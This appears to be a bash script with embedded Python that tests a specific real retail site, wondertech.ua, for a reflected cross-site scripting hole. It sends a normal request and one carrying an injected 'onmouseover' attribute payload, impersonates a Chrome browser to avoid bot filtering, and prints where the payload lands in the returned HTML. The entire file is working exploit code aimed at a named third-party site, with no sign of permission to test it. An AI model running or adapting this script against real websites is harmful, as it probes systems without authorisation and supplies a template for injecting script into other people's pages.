#!/bin/bash
# Deterministic XSS acceptance check for wondertech.ua/cables (one request pair).
set -uo pipefail
BASE_URL='https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011'
PAYLOAD='%22%20onmouseover%3D%22alert(1)%22'
EXP_URL="https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011${PAYLOAD}"

python3 - "$BASE_URL" "$EXP_URL" <<'PY'
import sys
from curl_cffi import requests as creq

base, exp = sys.argv[1], sys.argv[2]
for name, url in (("baseline", base), ("exploit", exp)):
    r = creq.get(url, impersonate="chrome", timeout=60, allow_redirects=True)
    open(f"/tmp/acc_{name}.html", "w", encoding="utf-8", errors="replace").write(r.text)
    body = r.text
    print(f"{name}: code={r.status_code} size={len(body.encode('utf-8'))} "
          f"onmouseover={body.count('onmouseover')} alerts={body.count('alert(1)')}")
    print(f"{name}_url={url}")

body = open("/tmp/acc_exploit.html", encoding="utf-8", errors="replace").read()
i = body.find("onmouseover")
if i >= 0:
    start = max(0, i - 90)
    print("sink:", body[start:i + 40].replace("\n", " ")[:180])
else:
    print("sink: не найден")
PY
